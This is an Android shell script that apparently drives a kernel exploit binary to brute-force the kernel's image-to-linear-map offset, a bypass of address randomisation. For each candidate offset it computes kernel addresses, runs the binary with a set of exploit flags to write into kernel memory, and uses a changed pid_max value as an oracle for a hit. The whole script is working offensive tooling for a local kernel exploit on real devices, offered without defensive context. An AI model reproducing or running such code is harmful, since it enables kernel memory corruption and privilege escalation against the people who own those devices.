#!/system/bin/sh
# Brute-force the image->linear-map delta with the pid_max readback oracle.
#
#   T = PAGE_OFFSET | (delta + 0x3704648)      (pid_max, world-readable int)
#   V = PAGE_OFFSET | (delta + 0x3eeac34)      (crng_init_cnt .. sysctl_bootid tail)
#
# A run whose delta is correct changes /proc/sys/kernel/pid_max to low32(V);
# a wrong delta writes into some other page and pid_max stays 32768.
cd /data/local/tmp || exit 1
BIN=${1:-./glkUQ}
OUT=/data/local/tmp/delta_scan.log
: > "$OUT"

base_off() {
  # $1 = delta (hex)  -> prints two zero-padded 64-bit aliases
  python3 - "$1" <<'EOF' 2>/dev/null
import sys
d=int(sys.argv[1],16)
print("%016x %016x" % (0xffffff8000000000+d+0x3704648, 0xffffff8000000000+d+0x3eeac34))
EOF
}

for D in 80000 80080000 8000000 40080000 1000000; do
  ADDR=$(base_off $D)
  if [ -z "$ADDR" ]; then
    # no python: fall back to awk (64-bit doubles unsafe, so only for small deltas)
    ADDR=""
  fi
  echo "=== delta=$D addrs=$ADDR" | tee -a "$OUT"
  [ -z "$ADDR" ] && { echo "no python on device" | tee -a "$OUT"; exit 1; }
  T=$(echo "$ADDR" | cut -d' ' -f1)
  V=$(echo "$ADDR" | cut -d' ' -f2)
  env GLK_TARGET_RAW=$T GLK_PARENT_RAW=$V \
      GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
      GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
      GLK_DRIVE=1 GLK_ARM_CHILD=1 \
      timeout 120 "$BIN" --load-prebuilt-profile ./profile.bin > /data/local/tmp/delta_$D.log 2>&1
  rc=$?
  PM=$(cat /proc/sys/kernel/pid_max)
  BI=$(cat /proc/sys/kernel/random/boot_id)
  echo "delta=$D rc=$rc pid_max=$PM boot_id=$BI" | tee -a "$OUT"
  grep 'arm_child' /data/local/tmp/delta_$D.log | tail -1 | tee -a "$OUT"
  if [ "$PM" != "32768" ]; then
    echo "HIT delta=$D pid_max=$PM" | tee -a "$OUT"
    break
  fi
done
echo done
